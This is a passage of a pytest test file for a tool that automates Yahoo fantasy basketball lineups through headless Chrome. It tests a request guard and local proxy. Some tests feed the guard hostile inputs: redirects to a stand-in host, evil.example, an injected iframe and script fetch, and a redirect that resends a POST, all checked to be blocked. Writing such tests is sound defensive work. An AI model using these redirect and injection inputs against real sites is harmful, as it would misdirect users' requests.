"""Browser session, login and the ``lineups login`` command.

Browser tests (marked ``browser``) drive a real headless Chrome. The Yahoo origin
is stubbed with ``context.route`` (registered before the guard, so the guard
always runs first). Redirect hops bypass every route, so Chrome is pointed at a
local proxy: it serves plain-HTTP hops from a canned table, answers ``CONNECT`` to
the Yahoo hosts with a real TLS server (a throwaway self-signed certificate) that
serves the same stub, and refuses every other ``CONNECT``, so nothing the guard
and the stub do not handle reaches the internet. A ``Stub(real=True)`` sends
everything to that server, so its redirects are a real server's, not fulfilled ones.
"""

import base64
import dataclasses
import gzip
import json
import os
import shlex
import socket
import ssl
import subprocess
import threading
import time
from collections import OrderedDict
from contextlib import contextmanager, suppress
from dataclasses import dataclass, field
from datetime import UTC, date, datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from types import SimpleNamespace
from typing import ClassVar
from urllib.parse import parse_qs, urlencode, urljoin

import h2.config
import h2.connection
import h2.events
import h2.exceptions
import pytest
from playwright.sync_api import Error as PlaywrightError
from playwright.sync_api import sync_playwright as real_sync_playwright

from lineups_agent import cli, paths, tested_chrome
from lineups_agent.browser import login as login_mod
from lineups_agent.browser import session as session_mod
from lineups_agent.browser.guard import AddDrop, GuardRules
from lineups_agent.browser.session import (
    ADD_FORM,
    SET_DROP_JS,
    SUBMIT_JS,
    UNSAFE_REDIRECT,
    AddDropUnconfirmed,
    BrowserBusy,
    BrowserSession,
    FetchFailed,
    InMemoryPageCounter,
    MissingRoster,
    NeedsLogin,
    PageBudgetExceeded,
    PageResult,
    PreloadingOn,
    ProfileLock,
    UnguardedApisPresent,
    add_form_problem,
    detect_auth_problem,
    disable_session_restore,
    forget_variations_seed,
    il_player_slots,
)
from lineups_agent.config import Limits
from lineups_agent.yahoo.parsers import parse_add_form

BASE = "https://basketball.fantasysports.yahoo.com"
TEAM_URL = f"{BASE}/nba/51006/9"
SAVE_URL = f"{BASE}/nba/51006/9/editroster"
OWN = frozenset({("51006", "9")})
FAST = Limits(delay_min_s=0, delay_max_s=0)

HIDDEN = (
    '<input type="hidden" name="date" value="2026-11-25">'
    '<input type="hidden" name="stat1" value="S">'
    '<input type="hidden" name="stat2" value="D">'
    '<input type="hidden" name="crumb" value="X">'
    '<input type="hidden" name="jsubmit" value="Save Changes">'
)
HIDDEN_FIELDS = [
    ("date", "2026-11-25"),
    ("stat1", "S"),
    ("stat2", "D"),
    ("crumb", "X"),
    ("jsubmit", "Save Changes"),
]


def row(pos: str, player_id: str, options: tuple[str, ...]) -> str:
    opts = "".join(
        f'<option value="{o}"{" selected" if o == pos else ""}>{o}</option>' for o in options
    )
    return (
        f'<tr><td class="pos"><div><span class="pos-label" data-pos="{pos}">{pos}'
        f'</span></div></td><td class="player">p{player_id}</td>'
        f'<td><select name="{player_id}">{opts}</select></td></tr>'
    )


def team_page(*rows: str, action: str = "/nba/51006/9/editroster") -> str:
    return (
        "<!doctype html><html><body>"
        f'<form id="roster-edit-form" method="post" action="{action}">{HIDDEN}'
        f'<table id="statTable0"><tbody>{"".join(rows)}</tbody></table>'
        "</form></body></html>"
    )


TEAM_HTML = team_page(
    row("PG", "6057", ("PG", "Util", "BN")),
    row("C", "5294", ("C", "Util", "BN")),
)
FULL_FIELDS = [*HIDDEN_FIELDS, ("6057", "Util"), ("5294", "C")]
TEAM_IL_HTML = team_page(
    row("PG", "6057", ("PG", "Util", "BN", "IL")),
    row("IL", "5660", ("IL", "BN")),
    row("IL+", "6018", ("IL+", "BN")),
)


# -- pure helpers --------------------------------------------------------------


def test_il_player_slots_reads_il_and_il_plus_rows():
    assert il_player_slots(TEAM_IL_HTML) == {"5660": "IL", "6018": "IL+"}


def test_il_player_slots_ignores_other_tables_and_slots():
    other = (
        '<table id="statTable1"><tr><td class="pos"><span class="pos-label" '
        'data-pos="IL">IL</span></td><td><select name="999"></select></td></tr></table>'
    )
    assert il_player_slots(TEAM_HTML + other) == {}
    assert il_player_slots("<html>no table</html>") == {}


def test_il_player_slots_strict_requires_table_and_form():
    assert il_player_slots(TEAM_IL_HTML, strict=True) == {"5660": "IL", "6018": "IL+"}
    no_table = TEAM_HTML.replace('id="statTable0"', 'id="other"')
    no_form = TEAM_HTML.replace('id="roster-edit-form"', 'id="other-form"')
    for page in (no_table, no_form, "<html></html>"):
        assert il_player_slots(page) == {}
        with pytest.raises(MissingRoster):
            il_player_slots(page, strict=True)


def test_profile_lock_second_holder_busy(tmp_path):
    with ProfileLock(tmp_path), pytest.raises(BrowserBusy):
        ProfileLock(tmp_path).__enter__()
    with ProfileLock(tmp_path):
        pass


def test_disable_session_restore_keeps_other_prefs(tmp_path):
    prefs = tmp_path / "Default" / "Preferences"
    prefs.parent.mkdir()
    prefs.write_text(json.dumps({"keep": 1, "session": {"restore_on_startup": 1}}))
    disable_session_restore(tmp_path)
    data = json.loads(prefs.read_text())
    assert data["keep"] == 1
    assert data["session"] == {"restore_on_startup": 5, "startup_urls": []}


@pytest.mark.parametrize(
    ("net", "kept"),
    [({"keep": 1, "network_prediction_options": 0}, {"keep": 1}), ("garbled", {})],
)
def test_disable_session_restore_turns_preloading_off(tmp_path, net, kept):
    prefs = tmp_path / "Default" / "Preferences"
    prefs.parent.mkdir()
    prefs.write_text(json.dumps({"net": net}))
    disable_session_restore(tmp_path)
    # Chrome's "Preload pages" setting, off: no speculation-rules prefetch or prerender.
    assert json.loads(prefs.read_text())["net"] == {**kept, "network_prediction_options": 2}


@pytest.mark.parametrize(
    ("before", "after"),
    [
        (
            {"safebrowsing": {"enabled": True, "keep": 1}, "autofill": {"keep": 2}},
            {"safebrowsing": {"enabled": False, "keep": 1}, "autofill": {"keep": 2}},
        ),
        ({"safebrowsing": "garbled", "autofill": 3}, {"safebrowsing": {"enabled": False}}),
    ],
)
def test_disable_session_restore_turns_googles_services_off(tmp_path, before, after):
    prefs = tmp_path / "Default" / "Preferences"
    prefs.parent.mkdir()
    prefs.write_text(json.dumps({**before, "credentials_enable_service": True}))
    disable_session_restore(tmp_path)
    data = json.loads(prefs.read_text())
    # Safe Browsing, and every kind of Autofill (each sends forms to Google on its own).
    assert data["safebrowsing"] == after["safebrowsing"]
    assert data["autofill"] == {
        **after.get("autofill", {}),
        "profile_enabled": False,
        "credit_card_enabled": False,
    }
    assert data["credentials_enable_service"] is False


def test_disable_session_restore_leaves_safe_browsing_on_for_the_login_window(tmp_path):
    disable_session_restore(tmp_path, safe_browsing=True)
    data = json.loads((tmp_path / "Default" / "Preferences").read_text())
    assert data["safebrowsing"] == {"enabled": True}
    # Autofill and password saving stay off there too.
    assert data["autofill"] == {"profile_enabled": False, "credit_card_enabled": False}
    assert data["credentials_enable_service"] is False


def test_forget_variations_seed_deletes_the_seed_files_and_keys_and_keeps_the_rest(tmp_path):
    for name in ("VariationsSeedV2", "VariationsSafeSeedV2", "Variations", "First Run"):
        (tmp_path / name).write_bytes(b"x")
    state = {
        "variations_seed_serial_number": "s",
        "variations_sticky_studies": "Study/Group",
        "variations_compressed_seed": "seed",
        "browser": {"variations_kept": 1},
        "profile": {"info_cache": {}},
    }
    (tmp_path / "Local State").write_text(json.dumps(state))
    forget_variations_seed(tmp_path)
    assert sorted(p.name for p in tmp_path.iterdir()) == ["First Run", "Local State"]
    assert json.loads((tmp_path / "Local State").read_text()) == {
        "browser": {"variations_kept": 1},
        "profile": {"info_cache": {}},
    }


def test_forget_variations_seed_leaves_a_directory_of_a_seed_files_name(tmp_path):
    (tmp_path / "Variations").mkdir()
    (tmp_path / "VariationsSeedV2").write_bytes(b"x")
    forget_variations_seed(tmp_path)
    assert sorted(p.name for p in tmp_path.iterdir()) == ["Variations"]


@pytest.mark.parametrize("local_state", [None, "{not json", "[1]"])
def test_forget_variations_seed_leaves_a_missing_or_unreadable_local_state(tmp_path, local_state):
    (tmp_path / "VariationsSeedV2").write_bytes(b"x")
    if local_state is not None:
        (tmp_path / "Local State").write_text(local_state)
    forget_variations_seed(tmp_path)
    assert not (tmp_path / "VariationsSeedV2").exists()
    if local_state is None:
        assert not (tmp_path / "Local State").exists()
    else:  # Chrome discards a file it can't read
        assert (tmp_path / "Local State").read_text() == local_state


def test_detect_auth_problem():
    assert detect_auth_problem("https://login.yahoo.com/?done=x", "") is not None
    assert detect_auth_problem(TEAM_URL, "<p>Please verify you are human</p>") == "captcha"
    assert detect_auth_problem(TEAM_URL, "<html>roster</html>") is None


def test_in_memory_page_counter_counts_per_account_and_day():
    days = iter(["d1", "d1", "d1", "d2"])
    counter = InMemoryPageCounter(today=lambda: next(days))
    assert [counter("h2h"), counter("h2h"), counter("roto"), counter("h2h")] == [
        1,
        2,
        1,
        1,
    ]


@dataclass
class _FakeFrame:
    parent_frame: object = None


@dataclass
class _FakeRequest:
    url: str
    method: str = "GET"
    resource_type: str = "document"
    post_data: str | None = None
    headers: dict = field(default_factory=dict)
    frame: _FakeFrame = field(default_factory=_FakeFrame)

    def is_navigation_request(self) -> bool:
        return True


@dataclass
class _FakeRoute:
    calls: list = field(default_factory=list)

    def fallback(self) -> None:
        self.calls.append("fallback")

    def abort(self, reason: str) -> None:
        self.calls.append(f"abort:{reason}")


ADD_PAGE_URL = f"{BASE}/nba/51006/addplayer?apid=6632"
SUBFRAME = _FakeFrame(parent_frame=_FakeFrame())


def route_once(session: BrowserSession, request: _FakeRequest) -> list:
    route = _FakeRoute()
    session._on_route(route, request)
    return route.calls


@pytest.mark.parametrize(
    ("account", "sent"), [("roto", ["fallback"]), ("h2h", ["abort:blockedbyclient"])]
)
def test_route_lets_the_armed_add_page_out_only_for_the_roto_session(account, sent):
    """The route hook hands the guard its account, the frame and the armed URL: the
    armed add/drop page of an own league leaves from the roto session only."""
    blocked = []
    session = BrowserSession(account, OWN, FAST, lambda *b: blocked.append(b))
    session._armed_add_page = ADD_PAGE_URL
    assert route_once(session, _FakeRequest(ADD_PAGE_URL)) == sent
    assert bool(blocked) is (account == "h2h")


def test_route_lets_the_armed_add_page_out_once():
    session = BrowserSession("roto", OWN, FAST)
    session._armed_add_page = ADD_PAGE_URL
    assert route_once(session, _FakeRequest(ADD_PAGE_URL)) == ["fallback"]
    assert session._armed_add_page is None
    assert route_once(session, _FakeRequest(ADD_PAGE_URL)) == ["abort:blockedbyclient"]


@pytest.mark.parametrize(
    ("armed", "req"),
    [
        (None, _FakeRequest(ADD_PAGE_URL)),  # nothing armed: a page script's navigation
        (ADD_PAGE_URL, _FakeRequest(ADD_PAGE_URL, frame=SUBFRAME)),  # an iframe
        (ADD_PAGE_URL, _FakeRequest(f"{BASE}/nba/51006/addplayer?apid=1")),  # a stray id
    ],
)
def test_route_blocks_add_pages_that_are_not_the_armed_top_frame_load(armed, req):
    session = BrowserSession("roto", OWN, FAST)
    session._armed_add_page = armed
    assert route_once(session, req) == ["abort:blockedbyclient"]
    assert session._armed_add_page == armed  # a blocked request doesn't use it up


class _ArmedLoad:
    """Stands in for BrowserSession._load and the page: records what is armed while
    it paces (before navigating) and when the page navigates."""

    def __init__(self, session: BrowserSession, status: int = 200, error: Exception | None = None):
        self.session, self.status, self.error = session, status, error
        self.armed: list[str | None] = []
        session._load, session._page = self, self

    def goto(self, url, wait_until):
        self.armed.append(self.session._armed_add_page)
        if self.error is not None:
            raise self.error

    def __call__(self, url, navigate):
        self.armed.append(self.session._armed_add_page)  # pacing: nothing armed yet
        navigate()
        return self.status, f"page {url}"


def test_fetch_add_page_grants_the_browser_wide_session_the_add_url_for_that_load_only():
    session = BrowserSession("roto", OWN, FAST)
    seen = []
    session._load = lambda url, navigate: (navigate(), seen.append(session._loading_add_page))
    session._page = SimpleNamespace(goto=lambda url, wait_until: None)
    with pytest.raises(TypeError):  # the stub's result is not a (status, page) pair
        session.fetch_add_page("51006", "6632")
    assert seen == [ADD_PAGE_URL] and session._loading_add_page is None


def test_fetch_add_page_arms_exactly_the_add_url_for_one_load():
    session = BrowserSession("roto", OWN, FAST)
    load = _ArmedLoad(session)
    assert session.fetch_add_page("51006", "6632") == f"page {ADD_PAGE_URL}"
    assert load.armed == [None, ADD_PAGE_URL]
    assert session._armed_add_page is None


@pytest.mark.parametrize(
    ("status", "error"), [(200, FetchFailed("roto", "navigation blocked by guard")), (503, None)]
)
def test_fetch_add_page_disarms_on_failure_and_never_retries(status, error):
    session = BrowserSession("roto", OWN, FAST)
    load = _ArmedLoad(session, status, error)
    with pytest.raises(FetchFailed):
        session.fetch_add_page("51006", "6632")
    assert load.armed == [None, ADD_PAGE_URL]  # one load, no retry
    assert session._armed_add_page is None


# -- login and the CLI ------------------------------------------------------------


@pytest.fixture
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("LINEUPS_AGENT_HOME", str(tmp_path))
    return tmp_path


class FakeChrome:
    """Stands in for the Chrome process: runs until terminated (or ``checks`` polls)."""

    def __init__(self, argv, checks=None):
        self.argv = argv
        self.calls: list[str] = []
        self.returncode = None
        self._checks = checks

    def poll(self):
        if self._checks is not None:
            self._checks -= 1
            if self._checks <= 0:
                self.returncode = 0
        return self.returncode

    def wait(self, timeout=None):
        self.calls.append(f"wait({timeout})")
        if self.returncode is None and timeout is not None:
            raise subprocess.TimeoutExpired("chrome", timeout)
        self.returncode = 0 if self.returncode is None else self.returncode
        return self.returncode

    def terminate(self):
        self.calls.append("terminate")
        self.returncode = 0

    def kill(self):
        self.calls.append("kill")
        self.returncode = -9


@pytest.fixture
def chrome_env(home, tmp_path, monkeypatch):
    binary = tmp_path / "Google Chrome"
    binary.write_text("#!/bin/sh\n")
    binary.chmod(0o755)
    monkeypatch.setenv("LINEUPS_AGENT_CHROME", str(binary))
    launched: list[FakeChrome] = []
    kwargs: dict = {}

    def popen(argv, **kw):
        kwargs.update(kw)
        launched.append(FakeChrome(argv))
        return launched[-1]

    monkeypatch.setattr(login_mod.subprocess, "Popen", popen)
    return binary, launched, kwargs


def test_login_opens_plain_chrome_on_the_account_profile(chrome_env, capsys):
    binary, launched, kwargs = chrome_env
    assert login_mod.login("roto", stdin_is_tty=True, read_line=lambda _: None) == 0
    [proc] = launched
    profile = paths.profile_dir("roto")
    assert proc.argv == [
        str(binary),
        f"--user-data-dir={profile}",
        "--no-first-run",
        "--no-default-browser-check",
        "--new-window",
        # Its components would land in the profile the session reads. Background
        # networking stays on: Safe Browsing's lists (its seed goes before each session).
        "--disable-component-update",
        "https://login.yahoo.com/",
    ]
    for flag in ("remote-debugging", "enable-automation", "headless", "mock-keychain"):
        assert flag not in " ".join(proc.argv)
    assert proc.calls[-2:] == ["terminate", f"wait({login_mod.CHROME_QUIT_TIMEOUT_S})"]
    assert len(kwargs["pass_fds"]) == 1  # Chrome itself keeps the profile lock
    prefs = json.loads((profile / "Default" / "Preferences").read_text())
    assert prefs["session"]["restore_on_startup"] == 5
    assert "Login session saved" in capsys.readouterr().out


@pytest.mark.parametrize("tty", [True, False])
def test_login_bbm_opens_basketball_monsters_login_on_its_own_profile(chrome_env, capsys, tty):
    binary, launched, _ = chrome_env
    assert login_mod.login("bbm", stdin_is_tty=tty, read_line=lambda _: None) == 0
    [proc] = launched
    assert proc.argv[1] == f"--user-data-dir={paths.profile_dir('bbm')}"
    assert proc.argv[-1] == "https://basketballmonster.com/login.aspx"
    assert "yahoo" not in " ".join(proc.argv)
    assert "Log into Basketball Monster in the Chrome window" in capsys.readouterr().out


def test_cli_login_takes_the_bbm_profile(monkeypatch):
    seen = []
    monkeypatch.setattr(cli, "login", lambda account: seen.append(account) or 0)
    assert cli.main(["login", "bbm"]) == 0
    assert seen == ["bbm"]


def test_login_missing_chrome_exits_1(home, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("LINEUPS_AGENT_CHROME", str(tmp_path / "no-such-chrome"))
    monkeypatch.setattr(
        login_mod.subprocess, "Popen", lambda *a, **k: pytest.fail("must not start")
    )
    assert login_mod.login("h2h") == 1
    assert "LINEUPS_AGENT_CHROME" in capsys.readouterr().err


def test_login_default_chrome_path(monkeypatch):
    monkeypatch.delenv("LINEUPS_AGENT_CHROME", raising=False)
    assert str(login_mod.chrome_binary()) == (
        "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
    )


def test_login_refuses_profile_open_in_running_chrome(chrome_env, capsys):
    _, launched, _ = chrome_env
    profile = paths.profile_dir("h2h")
    profile.mkdir(parents=True)
    (profile / "SingletonLock").symlink_to(f"{socket.gethostname()}-{os.getpid()}")
    assert login_mod.login("h2h", stdin_is_tty=False) == 1
    assert launched == []
    assert "already open" in capsys.readouterr().err


def test_login_busy_profile_exits_1(chrome_env, capsys):
    _, launched, _ = chrome_env
    with ProfileLock(paths.profile_dir("h2h")):
        assert login_mod.login("h2h", stdin_is_tty=False) == 1
    assert launched == []
    assert "busy" in capsys.readouterr().err


def test_cli_login_dispatches_account(monkeypatch):
    seen = []
    monkeypatch.setattr(cli, "login", lambda account: seen.append(account) or 7)
    assert cli.main(["login", "roto"]) == 7
    assert seen == ["roto"]


def test_cli_login_rejects_unknown_account():
    with pytest.raises(SystemExit):
        cli.main(["login", "espn"])


# -- browser ----------------------------------------------------------------------


@dataclass
class Stub:
    """Fake Yahoo: url -> (status, headers, body). Records every POST it receives.
    ``real``: every request the guard lets out goes to the TLS server instead, which
    answers from the same table."""

    pages: dict[str, tuple[int, dict[str, str], str]] = field(default_factory=dict)
    posts: list[tuple[str, str | None, dict[str, str]]] = field(default_factory=list)
    seen: list[str] = field(default_factory=list)
    real: bool = False

    def install(self, context) -> None:
        context.route("**/*", self.handle)

    def answer(
        self, method: str, url: str, body: str | None, headers: dict[str, str]
    ) -> tuple[int, dict[str, str], str]:
        url = url.split("#", 1)[0]
        self.seen.append(f"{method} {url}")
        if method == "POST":
            self.posts.append((url, body, headers))
        status, extra, text = self.pages.get((method, url), self.pages.get(url, NOT_STUBBED))
        return status, {"Content-Type": "text/html", **extra}, text

    def handle(self, route, request) -> None:
        if self.real:
            route.fallback()  # to the network: the local proxy, then YahooOrigin
            return
        status, headers, body = self.answer(
            request.method, request.url, request.post_data, request.headers
        )
        route.fulfill(status=status, headers=headers, body=body)


NOT_STUBBED = (404, {}, "not stubbed")
YAHOO_TUNNELS = frozenset({"basketball.fantasysports.yahoo.com:443", "s.yimg.com:443"})


def html(body: str) -> tuple[int, dict[str, str], str]:
    return 200, {}, body


def redirect(location: str) -> tuple[int, dict[str, str], str]:
    return 302, {"Location": location}, ""


class YahooOrigin(BaseHTTPRequestHandler):
    """The Yahoo host behind the proxy's TLS tunnel: a real server answering from the
    session's ``Stub``, for what reaches the network (redirect hops, ``Stub(real=True)``)."""

    protocol_version = "HTTP/1.1"

    def _answer(self):
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length).decode() if length else None
        headers = {k.lower(): v for k, v in self.headers.items()}
        url = f"https://{self.headers['Host']}{self.path}"
        LocalProxy.seen.append(f"TLS {self.command} {url}")
        status, extra, text = LocalProxy.yahoo.answer(self.command, url, body, headers)
        payload = text.encode()
        self.send_response(status)
        for name, value in extra.items():
            self.send_header(name, value)
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    do_GET = do_POST = do_HEAD = _answer

    def log_message(self, *args):
        pass


class LocalProxy(BaseHTTPRequestHandler):
    """Chrome's only way out: answers plain-HTTP GETs from ``pages``, tunnels CONNECT
    to the Yahoo hosts into ``YahooOrigin`` while a ``yahoo`` stub is set, refuses
    every other CONNECT."""

    pages: ClassVar[dict[str, str]] = {}
    seen: ClassVar[list[str]] = []
    yahoo: ClassVar[Stub | None] = None
    tls: ClassVar[ssl.SSLContext | None] = None

    def do_GET(self):
        type(self).seen.append(f"GET {self.path}")
        body = type(self).pages.get(self.path, "not served").encode()
        self.send_response(200 if self.path in type(self).pages else 404)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_CONNECT(self):
        type(self).seen.append(f"CONNECT {self.path}")
        tls = type(self).tls
        if type(self).yahoo is None or tls is None or self.path not in YAHOO_TUNNELS:
            self.send_response(403)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.send_response(200, "Connection Established")
        self.end_headers()
        self.close_connection = True
        try:
            tunnel = tls.wrap_socket(self.connection, server_side=True)
        except (ssl.SSLError, OSError):
            return  # Chrome's own preconnects check the certificate and hang up
        with tunnel:
            YahooOrigin(tunnel, self.client_address, self.server)

    def log_message(self, *args):
        pass


@pytest.fixture(scope="session")
def yahoo_cert(tmp_path_factory) -> tuple[Path, Path]:
    """A throwaway self-signed certificate for the Yahoo host: (cert, key)."""
    folder = tmp_path_factory.mktemp("tls")
    key, cert = folder / "key.pem", folder / "cert.pem"
    subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1"]
        + ["-keyout", str(key), "-out", str(cert)]
        + ["-subj", "/CN=basketball.fantasysports.yahoo.com"],
        check=True,
        capture_output=True,
    )
    return cert, key


@pytest.fixture(scope="session")
def yahoo_tls(yahoo_cert) -> ssl.SSLContext:
    """A server context with that certificate."""
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(*yahoo_cert)
    return context


@pytest.fixture
def proxy(yahoo_tls):
    LocalProxy.pages, LocalProxy.seen = {}, []
    LocalProxy.yahoo, LocalProxy.tls = None, yahoo_tls
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), LocalProxy)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    yield {"server": f"http://127.0.0.1:{httpd.server_address[1]}"}
    httpd.shutdown()
    httpd.server_close()
    LocalProxy.yahoo = None


# Chrome's own fetch of the startup check page's icon. The guard denies it like any
# other request off Yahoo, but Chrome sends it whenever it likes, so it can land in the
# middle of what a test records (#83).
CHECK_PAGE_FAVICON = ("GET", urljoin(session_mod.STARTUP_CHECK_URL, "/favicon.ico"))


def record_blocks(blocks: list | None, alarms: list | None):
    """An ``on_block`` that records each block in ``blocks`` and its alarm in ``alarms``,
    all but ``CHECK_PAGE_FAVICON``'s."""

    def on_block(method: str, url: str, reason: str, alarming: bool) -> None:
        if (method, url) == CHECK_PAGE_FAVICON:
            return
        if blocks is not None:
            blocks.append((method, url, reason))
        if alarms is not None:
            alarms.append(alarming)

    return on_block


def test_the_recorded_blocks_leave_out_only_the_check_pages_favicon():
    blocks: list = []
    alarms: list = []
    on_block = record_blocks(blocks, alarms)
    on_block("GET", "https://lineups-agent.invalid/favicon.ico", "foreign host", True)
    on_block("POST", "https://lineups-agent.invalid/favicon.ico", "POST", True)
    on_block("GET", "https://lineups-agent.invalid/favicon.ico?x", "foreign host", True)
    on_block("GET", f"{BASE}/favicon.ico", "not allowed", False)
    assert blocks == [
        ("POST", "https://lineups-agent.invalid/favicon.ico", "POST"),
        ("GET", "https://lineups-agent.invalid/favicon.ico?x", "foreign host"),
        ("GET", f"{BASE}/favicon.ico", "not allowed"),
    ]
    assert alarms == [True, True, False]


def open_session(
    stub: Stub,
    proxy: dict,
    blocks: list | None = None,
    account: str = "h2h",
    alarms: list | None = None,
    **kwargs,
) -> BrowserSession:
    LocalProxy.yahoo = stub  # what reaches the network gets the same answers
    kwargs.setdefault("limits", FAST)
    return BrowserSession(
        account,
        OWN,
        on_block=record_blocks(blocks, alarms),
        sleep=lambda s: None,
        proxy=proxy,
        before_guard=stub.install,
        ignore_https_errors=True,  # the Yahoo tunnel's certificate is self-signed
        **kwargs,
    )


def pump_until(session: BrowserSession, condition, tries: int = 50) -> None:
    for _ in range(tries):
        if condition():
            return
        session._wait(100)


@pytest.mark.browser
def test_fetch_returns_page(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    with open_session(stub, proxy) as session:
        result = session.fetch(TEAM_URL)
        # No raw page or context: their APIRequestContext would bypass the guard.
        assert not hasattr(session, "page") and not hasattr(session, "context")
    assert result.url == result.final_url == TEAM_URL
    assert 'name="6057"' in result.html
    assert result.fetched_at.tzinfo is not None


@pytest.mark.browser
def test_fetch_add_page_loads_it_and_blocks_its_iframe_and_scripts(home, proxy):
    add_url = f"{BASE}/nba/51006/addplayer?apid=6632"
    stray = f"{BASE}/nba/51006/addplayer?apid=1"
    page = (
        "<!doctype html><html><body><form id='add-drop-players-form'></form>"
        f"<iframe src='{stray}'></iframe>"
        f"<script>fetch('{add_url}')</script></body></html>"
    )
    stub = Stub({add_url: html(page), stray: html("claim page")})
    blocks: list = []
    with open_session(stub, proxy, blocks, account="roto") as session:
        result = session.fetch_add_page("51006", "6632")
        pump_until(session, lambda: len(blocks) >= 2)
        with pytest.raises(FetchFailed):
            session.fetch(add_url)  # a plain fetch never arms it
    assert "add-drop-players-form" in result.html
    assert stub.seen == [f"GET {add_url}"]
    assert {(m, u) for m, u, _ in blocks} >= {("GET", stray), ("GET", add_url)}


@pytest.mark.browser
def test_denied_post_never_leaves(home, proxy):
    page = (
        "<!doctype html><html><body>"
        '<form id="f" method="post" action="/nba/51006/9/dropplayer">'
        '<input type="hidden" name="crumb" value="X"></form></body></html>'
    )
    stub = Stub({TEAM_URL: html(page)})
    blocks: list = []
    drop_url = f"{BASE}/nba/51006/9/dropplayer"
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        session._run_script("document.getElementById('f').submit()")
        pump_until(session, lambda: blocks)
    assert stub.posts == []
    assert blocks and blocks[0][:2] == ("POST", drop_url)
    assert blocks[0][2]


@pytest.mark.browser
def test_submit_lineup_posts_selected_values(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML), ("POST", SAVE_URL): html("<p>saved</p>")})
    blocks: list = []
    fields = [*HIDDEN_FIELDS, ("6057", "Util"), ("5294", "C")]
    with open_session(stub, proxy, blocks) as session:
        result = session.submit_lineup(TEAM_URL, fields)
    assert blocks == []
    [(url, body, headers)] = stub.posts
    assert url == SAVE_URL
    assert headers["content-type"].startswith("application/x-www-form-urlencoded")
    form = parse_qs(body)
    assert form["6057"] == ["Util"]
    assert form["crumb"] == ["X"]
    assert form["5294"] == ["C"]
    assert "saved" in result.html


EVIL = "https://evil.example"


def no_trace_of(host: str) -> bool:
    """Nothing went to ``host``: not even a CONNECT reached the proxy."""
    return not any(host in line for line in LocalProxy.seen)


@pytest.mark.browser
def test_a_get_redirect_to_plain_http_yahoo_is_stopped_before_it_leaves(home, proxy):
    hop = "http://basketball.fantasysports.yahoo.com/nba/51006/9"
    LocalProxy.pages[hop] = "<p>after redirect</p>"
    stub = Stub({TEAM_URL: redirect(hop)})
    blocks: list = []
    with (
        open_session(stub, proxy, blocks) as session,
        pytest.raises(FetchFailed, match="blocked by guard"),
    ):
        session.fetch(TEAM_URL)
    assert f"GET {hop}" not in LocalProxy.seen
    assert blocks == [("GET", hop, "redirect: Yahoo requests must use https")]


@pytest.mark.browser
def test_a_get_navigations_hop_off_yahoo_is_stopped_before_it_leaves(home, proxy):
    stub = Stub({TEAM_URL: redirect(f"{EVIL}/x")}, real=True)
    blocks: list = []
    alarms: list = []
    with (
        open_session(stub, proxy, blocks, alarms=alarms) as session,
        pytest.raises(FetchFailed, match="blocked by guard"),
    ):
        session.fetch(TEAM_URL)
    assert f"TLS GET {TEAM_URL}" in LocalProxy.seen  # a real server's redirect
    assert blocks == [("GET", f"{EVIL}/x", "redirect: foreign host evil.example")]
    assert alarms == [True]
    assert no_trace_of("evil.example")


@pytest.mark.browser
@pytest.mark.parametrize("status", [307, 308])
def test_a_redirect_that_would_send_the_lineup_post_again_is_denied_before_it_leaves(
    home, proxy, status
):
    # A real server (the TLS origin behind the proxy) answers the save with a
    # redirect that keeps the method: Chrome would POST the body again, past the
    # route hook. The hop guard stops it before it leaves.
    target = f"{BASE}/nba/51006/9/elsewhere"
    stub = Stub(
        {
            TEAM_URL: html(TEAM_HTML),
            ("POST", SAVE_URL): (status, {"Location": target}, ""),
            ("POST", target): html("sent again"),
        },
        real=True,
    )
    blocks: list = []
    alarms: list = []
    with (
        open_session(stub, proxy, blocks, alarms=alarms) as session,
        pytest.raises(FetchFailed, match="blocked by guard"),
    ):
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert f"TLS POST {SAVE_URL}" in LocalProxy.seen
    assert [url for url, _, _ in stub.posts] == [SAVE_URL]
    assert blocks == [("POST", target, "redirect would send the POST again")]
    assert alarms == [True]


@pytest.mark.browser
def test_a_302_after_a_lineup_post_loads_the_get_target_the_guard_allows(home, proxy):
    stub = Stub(
        {TEAM_URL: html(TEAM_HTML), ("POST", SAVE_URL): redirect("/nba/51006/9")}, real=True
    )
    blocks: list = []
    sent: list = []
    with open_session(stub, proxy, blocks, on_request=lambda *r: sent.append(r)) as session:
        result = session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert blocks == []
    assert result.final_url == TEAM_URL and 'name="6057"' in result.html
    assert stub.seen == [f"GET {TEAM_URL}", f"POST {SAVE_URL}", f"GET {TEAM_URL}"]
    # The route let out the load and the save, the hop guard the hop.
    assert sent == [("GET", TEAM_URL), ("POST", SAVE_URL), ("GET", TEAM_URL)]


@pytest.mark.browser
def test_a_302_after_a_lineup_post_to_a_page_the_guard_denies_never_leaves(home, proxy):
    target = f"{BASE}/nba/51006/9/dropplayer"
    stub = Stub(
        {TEAM_URL: html(TEAM_HTML), ("POST", SAVE_URL): redirect(target), target: html("x")},
        real=True,
    )
    blocks: list = []
    alarms: list = []
    with (
        open_session(stub, proxy, blocks, alarms=alarms) as session,
        pytest.raises(FetchFailed, match="blocked by guard"),
    ):
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert f"GET {target}" not in stub.seen
    assert blocks == [("GET", target, "redirect: action pattern '/dropplayer'")]
    assert alarms == [True]


@pytest.mark.browser
@pytest.mark.parametrize(
    ("location", "resolved"),
    [
        ("///evil.example/nba/51006/9", f"{EVIL}/nba/51006/9"),
